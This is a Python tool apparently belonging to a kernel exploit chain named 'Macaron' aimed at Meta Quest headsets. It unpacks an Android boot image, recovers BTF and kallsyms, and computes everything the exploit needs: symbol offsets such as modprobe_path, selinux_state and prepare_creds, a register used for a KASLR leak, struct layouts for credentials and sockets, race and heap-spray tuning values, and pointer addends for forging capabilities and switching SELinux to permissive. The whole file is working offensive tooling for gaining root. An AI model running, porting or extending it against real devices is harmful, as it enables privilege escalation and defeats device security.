#!/usr/bin/env python3
"""
gather_target.py - build a Macaron target JSON from a boot image (or raw kernel).

Extracts the kernel from an Android boot image, recovers its embedded BTF, converts the
kallsyms to an ELF with vmlinux-to-elf, and derives every offset the exploit needs:

  * kernel symbol offsets relative to _text (KASLR leak, udp_prot/init_net,
    selinux_state, modprobe_path, the sk_data_ready target (CFI "udp_lib_unhash.cfi_jt"
    stub or direct "udp_lib_unhash" when CFI is absent), the prepare_creds
    allocation callsite used by the perf cred leak)
  * struct layouts from BTF (cred, sock_common, sock, sk_buff_head, inet_sock,
    udp_sock, selinux_state)
  * exploit tuning constants (race pacing, pointer addends inside modprobe_path)
  * per-kernel KASLR leak register, sk_data_ready target, and feature flags
    (CFI, io_uring, AF_UNIX stream order-3 reclaim)
  * the 4.19-only Q2/Quest Pro capability-bounding-set raise feature and its
    cap_inheritable/cap_bset cred offsets

Inspired by fuguquest's port.py.

Examples:
  python3 tools/gather_target.py --boot q3_boot.img --build 53145330044500520 \\
      --name q3_53145330044500520 --model "Quest 3" --codename eureka
  python3 tools/gather_target.py --boot boot.img --device <serial>
  python3 tools/gather_target.py --kernel boot_unpack/boot/kernel --build ...

Optional environment overrides for tools:
  VMLINUX_TO_ELF, LLVM_NM, LLVM_OBJDUMP, PAHOLE, ADB
"""
import argparse
import hashlib
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(HERE)

ANDROID_BOOT_MAGIC = b"ANDROID!"
BTF_MAGIC = 0xEB9F

# Tuning defaults for the Macaron chain (hardware/timing, not kernel-build specific).
DEFAULT_EXPLOIT = {
    "max_attempts": 200000,
    "pool": 512,
    "scans": 64,
    "close_delay_us": 100,
    "spray": 8,
    "spin_base_ns": 1700,
    "spin_step_ns": 25,
    "spin_period": 21,
    "timer_ns": 2000,
    "v2_delta": 0x20,
    "scratch_addend": 0xE0,
}


def die(msg):
    print("ERROR: " + msg, file=sys.stderr)
    sys.exit(1)


def run(argv):
    return subprocess.run(argv, capture_output=True, text=True)


def tool(name, env, candidates=()):
    v = os.environ.get(env)
    if v:
        if os.path.sep in v and not os.path.exists(v):
            die(f"{env}={v} does not exist")
        return v
    for c in candidates:
        if os.path.sep in c and os.path.exists(c):
            return c
        w = shutil.which(c)
        if w:
            return w
    die(f"required tool '{name}' not found (set {env})")


def sha256(b):
    return hashlib.sha256(b).hexdigest()


# --------------------------------------------------------------------------- boot image
def extract_kernel(img):
    """Return (kernel_bytes, info). Handles Android boot v0..v4 and raw kernels."""
    if img[:8] != ANDROID_BOOT_MAGIC:
        return img, {"format": "raw", "kernel_offset": 0, "kernel_size": len(img)}

    header_version = struct.unpack_from("<I", img, 40)[0]
    if header_version not in (0, 1, 2, 3, 4):
        header_version = 0  # offset 40 was dt_size on very old v0 headers
    kernel_size = struct.unpack_from("<I", img, 8)[0]
    if header_version >= 3:
        offset = 4096  # v3/v4 headers are 4096-byte aligned; kernel follows the header page
    else:
        offset = struct.unpack_from("<I", img, 36)[0]
        if offset < 2048 or offset > 65536 or (offset & (offset - 1)) != 0:
            die(f"bad boot image page_size={offset}")
    if kernel_size == 0 or offset + kernel_size > len(img):
        die(f"bad boot image: kernel_size={kernel_size} offset={offset} file={len(img)}")
    return img[offset:offset + kernel_size], {
        "format": "android_boot",
        "header_version": header_version,
        "kernel_offset": offset,
        "kernel_size": kernel_size,
    }


# --------------------------------------------------------------------------- BTF
def find_btf(blob):
    """Scan for the largest valid BTF header+payload (q3 kernels embed BTF in the Image)."""
    best = None
    pos = 0
    magic = struct.pack("<H", BTF_MAGIC) + b"\x01\x00"
    while True:
        i = blob.find(magic, pos)
        if i < 0:
            break
        if i + 24 <= len(blob):
            try:
                m, ver, flags, hdr_len, type_off, type_len, str_off, str_len = \
                    struct.unpack_from("<HBBIIIII", blob, i)
            except struct.error:
                m = 0
            if (m == BTF_MAGIC and ver == 1 and 24 <= hdr_len <= 64
                    and type_len > 0 and str_len > 0
                    and type_off == 0
                    and i + hdr_len + type_len + str_len <= len(blob)):
                total = hdr_len + type_len + str_len
                if best is None or total > best[1]:
                    best = (i, total, blob[i:i + total])
        pos = i + 1
    return best


def pull_btf_from_device(serial):
    adb = tool("adb", "ADB", ["adb"])
    tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".btf")
    tmp.close()
    r = run([adb, "-s", serial, "pull", "/sys/kernel/btf/vmlinux", tmp.name])
    if r.returncode != 0 or os.path.getsize(tmp.name) == 0:
        os.unlink(tmp.name)
        return None
    b = open(tmp.name, "rb").read()
    os.unlink(tmp.name)
    return b if find_btf(b) else None


# --------------------------------------------------------------------------- symbols
def parse_nm(text):
    syms = {}
    for line in text.splitlines():
        f = line.split()
        if len(f) >= 3 and len(f[0]) == 16:
            try:
                syms.setdefault(f[2], int(f[0], 16))
            except ValueError:
                pass
    return syms


def find_prepare_creds_callsite(objdump, elf, prepare_creds, kmem_cache_alloc):
    """The perf tracepoint call_site for the cred allocation is the return address
    (instruction after the bl) of the kmem_cache_alloc call inside prepare_creds."""
    r = run([objdump, "-d", "--start-address=" + hex(prepare_creds),
             "--stop-address=" + hex(prepare_creds + 0x200), elf])
    for line in r.stdout.splitlines():
        m = re.match(r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+bl\s+0x([0-9a-f]+)", line)
        if not m:
            continue
        addr = int(m.group(1), 16)
        target = int(m.group(2), 16)
        if target == kmem_cache_alloc:
            return addr + 4
    return None


def find_ctype_register(objdump, elf, func_addr, ctype_addr, func_end):
    """Find the GPR loaded with the address of _ctype in process_preds.

    The malformed-filter WARN dumps all GPRs.  Compilers keep _ctype in a
    callee-saved register across the WARN path, so the target JSON records that
    register for the KASLR leak (x28 on 5.10, x22 on the 4.19 builds here).
    """
    r = run([objdump, "-d", "--start-address=" + hex(func_addr),
             "--stop-address=" + hex(func_end), elf])
    pages = {}
    reg = None
    for line in r.stdout.splitlines():
        m = re.match(r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+adrp\s+(x\d+),\s+0x([0-9a-f]+)", line)
        if m:
            pages[m.group(2)] = int(m.group(3), 16)
            continue
        m = re.match(r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+add\s+(x\d+),\s+(x\d+),\s+#(0x[0-9a-f]+|\d+)",
                     line)
        if m and m.group(3) in pages and \
                pages[m.group(3)] + int(m.group(4), 0) == ctype_addr:
            reg = m.group(2)
    return reg


# --------------------------------------------------------------------------- BTF structs
def pahole_struct(pahole, btf, name):
    r = run([pahole, "-F", "btf", "-C", name, btf])
    if r.returncode != 0 or not r.stdout.strip():
        die(f"pahole failed for struct {name}: {r.stderr.strip()}")
    size = None
    fields = {}
    for line in r.stdout.splitlines():
        m = re.search(r"/\*\s*size:\s*(\d+)", line)
        if m:
            size = int(m.group(1))
        if ";" not in line or "/*" not in line:
            continue
        lhs, rest = line.split(";", 1)
        if "/*" not in rest:
            continue
        comment = rest.split("/*", 1)[1].split("*/", 1)[0].strip()
        if ":" in comment:       # bitfield (e.g. "544: 1  1")
            continue
        m = re.match(r"(\d+)\s+(\d+)$", comment)
        if not m:
            continue
        off, sz = int(m.group(1)), int(m.group(2))
        fp = re.search(r"\(\*\s*([A-Za-z_]\w*)\s*\)", lhs)
        if fp:
            fname = fp.group(1)
        else:
            t = lhs.strip()
            t = re.sub(r"\[[^\]]*\]\s*$", "", t).strip()
            if not t or "{" in t:
                continue
            # skip nested struct/union closing lines like "} sk_backlog"
            t = t.lstrip("}").strip()
            if not t:
                continue
            fname = re.split(r"[\s*]+", t)[-1]
        if re.fullmatch(r"[A-Za-z_]\w*", fname):
            fields.setdefault(fname, (off, sz))
    if size is None:
        # pahole may omit the size comment for some types; derive from last field
        if fields:
            size = max(o + s for o, s in fields.values())
        else:
            die(f"could not parse size of struct {name}")
    return size, fields


def need(fields, name, struct):
    if name not in fields:
        die(f"struct {struct}: required field '{name}' not found")
    return fields[name][0]


# --------------------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(
        description="Extract Macaron target offsets from a boot image and emit a target JSON.")
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument("--boot", help="Android boot image (v0..v4)")
    src.add_argument("--kernel", help="raw arm64 kernel Image (or ELF)")
    ap.add_argument("--btf", help="BTF blob override (else extract from kernel; else adb from --device)")
    ap.add_argument("--name", help="target name (default q3_<build> or q3_<kernel release>)")
    ap.add_argument("--build", default="", help="build incremental (e.g. 53145330044500520)")
    ap.add_argument("--model", default="", help="device model string")
    ap.add_argument("--codename", default="", help="device codename")
    ap.add_argument("--security-patch", default="", help="security patch level")
    ap.add_argument("--device", default="", help="adb serial for build/model props (and BTF fallback)")
    ap.add_argument("--out", default=os.path.join(REPO, "targets"), help="output directory")
    ap.add_argument("--fake-page-size", type=lambda x: int(x, 0), default=32768,
                    help="UDP slab order-3 page size (default 32768)")
    ap.add_argument("--attr-len", type=lambda x: int(x, 0), default=8192,
                    help="datagram/filter length (default 8192)")
    ap.add_argument("--exploit-tuning", help="JSON file with exploit tuning overrides")
    ap.add_argument("--keep-temp", action="store_true")
    a = ap.parse_args()

    vmlinux_to_elf = tool("vmlinux-to-elf", "VMLINUX_TO_ELF",
                          ["/home/henry/vmlinuxenv/bin/vmlinux-to-elf", "vmlinux-to-elf"])
    llvm_nm = tool("llvm-nm", "LLVM_NM", ["llvm-nm"])
    llvm_objdump = tool("llvm-objdump", "LLVM_OBJDUMP", ["llvm-objdump"])
    pahole = tool("pahole", "PAHOLE", ["pahole"])

    path = os.path.abspath(a.boot or a.kernel)
    if not os.path.isfile(path):
        die(f"input not found: {path}")
    img = open(path, "rb").read()
    build = a.build
    model = a.model
    codename = a.codename
    secpatch = a.security_patch

    # optional device props (build number is not stored in the kernel image)
    if a.device:
        adb = tool("adb", "ADB", ["adb"])

        def prop(name):
            r = run([adb, "-s", a.device, "shell", "getprop", name])
            return r.stdout.strip() if r.returncode == 0 else ""

        build = build or prop("ro.build.version.incremental")
        model = model or prop("ro.product.model")
        codename = codename or prop("ro.product.device")
        secpatch = secpatch or prop("ro.build.version.security_patch")
        uname_r = ""
        r = run([adb, "-s", a.device, "shell", "uname", "-r"])
        if r.returncode == 0:
            uname_r = r.stdout.strip()

    wd = tempfile.mkdtemp(prefix="q3gather_")
    try:
        kernel, kinfo = extract_kernel(img)
        kernel_sha = sha256(kernel)
        kpath = os.path.join(wd, "kernel.bin")
        open(kpath, "wb").write(kernel)

        is_elf = kernel[:4] == b"\x7fELF"
        elf_path = os.path.join(wd, "vmlinux.elf")
        if is_elf:
            shutil.copyfile(kpath, elf_path)
        else:
            r = run([vmlinux_to_elf, kpath, elf_path])
            if r.returncode != 0 or not os.path.exists(elf_path):
                die("vmlinux-to-elf failed: " + (r.stderr or r.stdout)[-800:])
        elf = open(elf_path, "rb").read()

        # BTF: --btf override, embedded in raw kernel, embedded in ELF, or pulled from device
        btf = None
        btf_src = None
        if a.btf:
            btf = open(a.btf, "rb").read()
            if not find_btf(btf):
                die(f"{a.btf} is not a valid BTF blob")
            btf_src = "file"
        if btf is None:
            hit = find_btf(kernel)
            if hit:
                btf = hit[2]
                btf_src = f"kernel+{hit[0]:#x}"
        if btf is None:
            hit = find_btf(elf)
            if hit:
                btf = hit[2]
                btf_src = f"elf+{hit[0]:#x}"
        if btf is None and a.device:
            btf = pull_btf_from_device(a.device)
            if btf:
                btf_src = "device:/sys/kernel/btf/vmlinux"
        if btf is None:
            die("no BTF found in the kernel image; pass --btf <file> "
                "(e.g. pulled from /sys/kernel/btf/vmlinux) or --device <serial>")
        btf_path = os.path.join(wd, "vmlinux.btf")
        open(btf_path, "wb").write(btf)

        # kernel banner / release
        banner = None
        release = None
        for blob in (kernel, elf):
            for m in re.finditer(rb"Linux version ([0-9]+\.[^\s(]+)", blob):
                end = blob.find(b"\x00", m.start())
                if end < 0 or end - m.start() > 1024:
                    continue
                s = blob[m.start():end].decode("utf-8", "replace")
                if len(s) > 40 and ("#" in s or "SMP" in s):
                    if banner is None or len(s) > len(banner):
                        release = m.group(1).decode()
                        banner = s
            if banner:
                break
        if a.device and release and uname_r and uname_r != release:
            print(f"[!] WARNING: device uname -r = {uname_r}, image kernel = {release}")

        # symbols
        nm = run([llvm_nm, elf_path])
        syms = parse_nm(nm.stdout)
        required_syms = ["_text", "_ctype", "udp_prot", "init_net", "selinux_state",
                         "modprobe_path", "prepare_creds", "kmem_cache_alloc",
                         "process_preds"]
        missing = [s for s in required_syms if s not in syms]
        if missing:
            die("missing kernel symbols: " + ", ".join(missing))
        text = syms["_text"]
        if text & 0xFFF:
            die(f"_text is not page aligned: {text:#x}")

        # sk_data_ready callback target: a CFI jump-table stub when the kernel has
        # Clang CFI, otherwise the direct udp_lib_unhash function.
        if "udp_lib_unhash.cfi_jt" in syms and "udp_lib_unhash" in syms:
            sk_target_name = "udp_lib_unhash.cfi_jt"
            has_cfi = True
        elif "udp_lib_unhash" in syms:
            sk_target_name = "udp_lib_unhash"
            has_cfi = False
        else:
            die("missing udp_lib_unhash / udp_lib_unhash.cfi_jt symbol")
        has_io_uring = ("__arm64_sys_io_uring_setup" in syms or
                        "io_uring_setup" in syms)
        has_af_unix_stream = "unix_stream_sendmsg" in syms

        sym_off = {name: syms[name] - text for name in required_syms if name != "_text"}
        sym_off["sk_data_ready_target"] = syms[sk_target_name] - text
        sym_off["udp_lib_unhash"] = syms["udp_lib_unhash"] - text
        opt_syms = {}
        if "kptr_restrict" in syms:
            opt_syms["kptr_restrict"] = syms["kptr_restrict"] - text

        # register that carries _ctype at the process_preds WARN site
        text_addrs = []
        for line in nm.stdout.splitlines():
            f = line.split()
            if len(f) >= 3 and len(f[0]) == 16 and f[1] in ("t", "T"):
                try:
                    text_addrs.append(int(f[0], 16))
                except ValueError:
                    pass
        text_addrs = sorted(set(text_addrs))
        proc_addr = syms["process_preds"]
        nxt = next((x for x in text_addrs if x > proc_addr), proc_addr + 0x2000)
        kaslr_reg = find_ctype_register(llvm_objdump, elf_path, proc_addr,
                                        syms["_ctype"], min(nxt, proc_addr + 0x4000))
        if not kaslr_reg:
            die("could not determine which GPR holds _ctype in process_preds "
                "(needed for the WARN-register KASLR leak)")
        if not re.fullmatch(r"x(19|2[0-8])", kaslr_reg):
            print(f"[!] WARNING: _ctype register {kaslr_reg} in process_preds is not "
                  "callee-saved; the WARN register dump may not contain _ctype",
                  file=sys.stderr)

        callsite = find_prepare_creds_callsite(llvm_objdump, elf_path,
                                              syms["prepare_creds"], syms["kmem_cache_alloc"])
        if callsite is None:
            die("could not find the kmem_cache_alloc call inside prepare_creds")
        sym_off["prepare_creds_alloc_callsite"] = callsite - text

        # BTF struct layouts
        st = {}
        cred_size, cred_fields = pahole_struct(pahole, btf_path, "cred")
        sc_size, sc_fields = pahole_struct(pahole, btf_path, "sock_common")
        sk_size, sk_fields = pahole_struct(pahole, btf_path, "sock")
        sbh_size, sbh_fields = pahole_struct(pahole, btf_path, "sk_buff_head")
        inet_size, inet_fields = pahole_struct(pahole, btf_path, "inet_sock")
        udp_size, udp_fields = pahole_struct(pahole, btf_path, "udp_sock")
        sst_size, sst_fields = pahole_struct(pahole, btf_path, "selinux_state")

        # sanity checks on the layout assumptions the exploit makes
        if sc_size > sk_size:
            die("sock_common larger than sock")
        if "sk_rmem_alloc" not in sk_fields and "rmem_alloc" not in sk_fields:
            die("struct sock: neither sk_rmem_alloc nor sk_backlog.rmem_alloc found")
        if "enforcing" not in sst_fields or "initialized" not in sst_fields:
            die("struct selinux_state: enforcing/initialized fields not found in BTF")
        enf_off = sst_fields["enforcing"][0]
        ini_off = sst_fields["initialized"][0]
        if ini_off <= enf_off or enf_off + 8 > 16 or ini_off + 8 > 16:
            print(f"[!] WARNING: selinux_state enforcing={enf_off} initialized={ini_off} "
                  "is incompatible with the two-write permissive/initialized strategy",
                  file=sys.stderr)

        cred_alloc = (cred_size + 63) & ~63   # cred_jar uses SLAB_HWCACHE_ALIGN (64B line)
        # Q2 and Quest Pro use the 4.19 kernel and need the Phase 3 cap_bset /
        # cap_inheritable raise so a root exec keeps the forged capabilities.
        # Keep this off for the 5.10 Quest 3/3S targets.
        cap_bset_raise = bool(release and release.startswith("4.19"))
        cred_cap_fields = {
            "cap_permitted": hex(need(cred_fields, "cap_permitted", "cred")),
            "cap_effective": hex(need(cred_fields, "cap_effective", "cred")),
        }
        if cap_bset_raise:
            cred_cap_fields["securebits"] = hex(
                need(cred_fields, "securebits", "cred"))
            cred_cap_fields["cap_inheritable"] = hex(
                need(cred_fields, "cap_inheritable", "cred"))
            cred_cap_fields["cap_bset"] = hex(
                need(cred_fields, "cap_bset", "cred"))

        offsets_structs = {
            "cred": {
                "size": hex(cred_size),
                "alloc_size": hex(cred_alloc),
                "fields": cred_cap_fields,
            },
            "sock_common": {
                "size": hex(sc_size),
                "fields": {
                    "skc_family": hex(need(sc_fields, "skc_family", "sock_common")),
                    "skc_portaddr_node": hex(need(sc_fields, "skc_portaddr_node", "sock_common")),
                    "skc_prot": hex(need(sc_fields, "skc_prot", "sock_common")),
                    "skc_net": hex(need(sc_fields, "skc_net", "sock_common")),
                    "skc_flags": hex(need(sc_fields, "skc_flags", "sock_common")),
                    "skc_node": hex(need(sc_fields, "skc_node", "sock_common")),
                    "skc_refcnt": hex(need(sc_fields, "skc_refcnt", "sock_common")),
                },
            },
            "sock": {
                "size": hex(sk_size),
                "fields": {
                    "sk_receive_queue": hex(need(sk_fields, "sk_receive_queue", "sock")),
                    "sk_rmem_alloc": hex(need(sk_fields, "sk_rmem_alloc", "sock")
                                         if "sk_rmem_alloc" in sk_fields
                                         else sk_fields["rmem_alloc"][0]),
                    "sk_forward_alloc": hex(need(sk_fields, "sk_forward_alloc", "sock")),
                    "sk_rcvbuf": hex(need(sk_fields, "sk_rcvbuf", "sock")),
                    "sk_filter": hex(need(sk_fields, "sk_filter", "sock")),
                    "sk_data_ready": hex(need(sk_fields, "sk_data_ready", "sock")),
                    "sk_reuseport_cb": hex(need(sk_fields, "sk_reuseport_cb", "sock")),
                },
            },
            "sk_buff_head": {
                "size": hex(sbh_size),
                "fields": {
                    "prev": hex(need(sbh_fields, "prev", "sk_buff_head")),
                    "lock": hex(need(sbh_fields, "lock", "sk_buff_head")),
                },
            },
            "inet_sock": {
                "size": hex(inet_size),
                "fields": {"cmsg_flags": hex(need(inet_fields, "cmsg_flags", "inet_sock"))},
            },
            "udp_sock": {"size": hex(udp_size)},
            "selinux_state": {
                "size": hex(sst_size),
                "fields": {
                    k: hex(v[0]) for k, v in sst_fields.items()
                    if k in ("disabled", "enforcing", "checkreqprot", "initialized",
                             "policycap", "android_netlink_route",
                             "android_netlink_getneigh", "status_page", "avc",
                             "policy", "ss")
                },
            },
        }

        # exploit tuning + pointer addends chosen so low bytes encode the needed flags
        tuning = dict(DEFAULT_EXPLOIT)
        if a.exploit_tuning:
            tuning.update(json.load(open(a.exploit_tuning)))
        modprobe_low = sym_off["modprobe_path"] & 0xFF
        cap_add = (0xCF - modprobe_low) & 0xFF
        init_add = (0x01 - modprobe_low) & 0xFF
        v2_delta = int(tuning.get("v2_delta", 0x20))
        scratch_add = int(tuning.get("scratch_addend", 0xE0))
        if cap_add + v2_delta + 8 >= 256:
            print(f"[!] WARNING: cap pointer +8 ({cap_add + v2_delta + 8:#x}) leaves modprobe_path[256]; "
                  "choose different addends/target array", file=sys.stderr)
        if init_add + 8 >= 256:
            print(f"[!] WARNING: init pointer +8 ({init_add + 8:#x}) leaves modprobe_path[256]",
                  file=sys.stderr)
        if scratch_add + 8 > 256:
            die("scratch_addend + 8 exceeds modprobe_path[]")

        exploit = {
            "max_attempts": int(tuning["max_attempts"]),
            "pool": int(tuning["pool"]),
            "scans": int(tuning["scans"]),
            "close_delay_us": int(tuning["close_delay_us"]),
            "spray": int(tuning["spray"]),
            "spin_base_ns": int(tuning["spin_base_ns"]),
            "spin_step_ns": int(tuning["spin_step_ns"]),
            "spin_period": int(tuning["spin_period"]),
            "timer_ns": int(tuning["timer_ns"]),
            "cap_value_addend": f"{cap_add:#x}",
            "init_ptr_addend": f"{init_add:#x}",
            "scratch_addend": f"{scratch_add:#x}",
            "v2_delta": f"{v2_delta:#x}",
        }

        if not a.name:
            a.name = "q3_" + (build if build else (release or "unknown"))
        name = re.sub(r"[^A-Za-z0-9_.-]", "_", a.name)

        desc = f"Meta Quest 3 target, build {build or 'unknown'}, kernel {release or 'unknown'}"
        if model:
            desc = f"{model}" + (f" ({codename})" if codename else "") + \
                   f", build {build or 'unknown'}, kernel {release or 'unknown'}"

        target = {
            "schema": 1,
            "name": name,
            "description": desc,
            "device": {
                "model": model,
                "codename": codename,
                "build_incremental": build,
                "security_patch": secpatch,
                "kernel_release": release or "",
                "kernel_banner": banner or "",
                "architecture": "aarch64" if kernel[0x38:0x3C] == b"ARMd" or is_elf else "unknown",
            },
            "provenance": {
                "input_sha256": sha256(img),
                "kernel_sha256": kernel_sha,
                "vmlinux_elf_sha256": sha256(elf),
                "btf_sha256": sha256(btf),
                "btf_source": btf_src,
                "input_format": kinfo["format"],
                "kernel_offset": hex(kinfo["kernel_offset"]),
                "kernel_size": hex(kinfo["kernel_size"]),
                "symbol_base": hex(text),
            },
            "kernel": {
                "text_static": hex(text),
                "kaslr_leak_register": kaslr_reg,
                "kaslr_alignment": "0x200000",
                "features": {
                    "cfi": has_cfi,
                    "io_uring": has_io_uring,
                    "af_unix_stream": has_af_unix_stream,
                    "cap_bset_raise": cap_bset_raise,
                },
                "symbols": {
                    "ctype": hex(sym_off["_ctype"]),
                    "sk_data_ready_target": hex(sym_off["sk_data_ready_target"]),
                    "udp_lib_unhash": hex(sym_off["udp_lib_unhash"]),
                    "udp_prot": hex(sym_off["udp_prot"]),
                    "init_net": hex(sym_off["init_net"]),
                    "selinux_state": hex(sym_off["selinux_state"]),
                    "modprobe_path": hex(sym_off["modprobe_path"]),
                    "prepare_creds": hex(sym_off["prepare_creds"]),
                    "kmem_cache_alloc": hex(sym_off["kmem_cache_alloc"]),
                    "prepare_creds_alloc_callsite": hex(sym_off["prepare_creds_alloc_callsite"]),
                    **{k: hex(v) for k, v in opt_syms.items()},
                },
            },
            "structs": offsets_structs,
            "heap": {
                "fake_page_size": hex(a.fake_page_size),
                "fake_slot_size": hex(udp_size),
                "attr_len": hex(a.attr_len),
            },
            "exploit": exploit,
        }

        os.makedirs(a.out, exist_ok=True)
        outp = os.path.join(a.out, name + ".json")
        with open(outp, "w") as f:
            json.dump(target, f, indent=2)
            f.write("\n")

        print(f"[+] kernel: {kinfo['format']} offset={kinfo['kernel_offset']:#x} "
              f"size={kinfo['kernel_size']} sha256={kernel_sha[:16]}...")
        print(f"[+] kernel release: {release}")
        print(f"[+] banner: {(banner or '')[:160]}...")
        print(f"[+] BTF: {btf_src} ({len(btf)} bytes)")
        print(f"[+] _text={text:#x}")
        print(f"[+] KASLR leak register: {kaslr_reg}; CFI: {has_cfi}; "
              f"io_uring: {has_io_uring}; af_unix_stream: {has_af_unix_stream}")
        print(f"[+] sk_data_ready target: {sk_target_name} ({syms[sk_target_name]:#x})")
        for label, key in (("ctype", "_ctype"),
                           ("sk_data_ready_target", "sk_data_ready_target"),
                           ("udp_lib_unhash", "udp_lib_unhash"),
                           ("udp_prot", "udp_prot"),
                           ("init_net", "init_net"),
                           ("selinux_state", "selinux_state"),
                           ("modprobe_path", "modprobe_path"),
                           ("prepare_creds", "prepare_creds"),
                           ("kmem_cache_alloc", "kmem_cache_alloc"),
                           ("prepare_creds_alloc_callsite",
                            "prepare_creds_alloc_callsite")):
            print(f"    {label:32s} {sym_off[key]:#x}")
        print(f"[+] structs: cred={cred_size} sock={sk_size} sock_common={sc_size} "
              f"udp_sock={udp_size} selinux_state={sst_size}")
        print(f"[+] pointer addends: cap={cap_add:#x} init={init_add:#x} scratch={scratch_add:#x}")
        print(f"[+] wrote {outp}")
        if not build:
            print("[!] device.build_incremental is empty: pass --build <incremental> so the "
                  "exploit can auto-select this target on-device (or run with --device).")
    finally:
        if not a.keep_temp:
            shutil.rmtree(wd, ignore_errors=True)
        else:
            print(f"[*] kept temp work dir: {wd}")


if __name__ == "__main__":
    main()
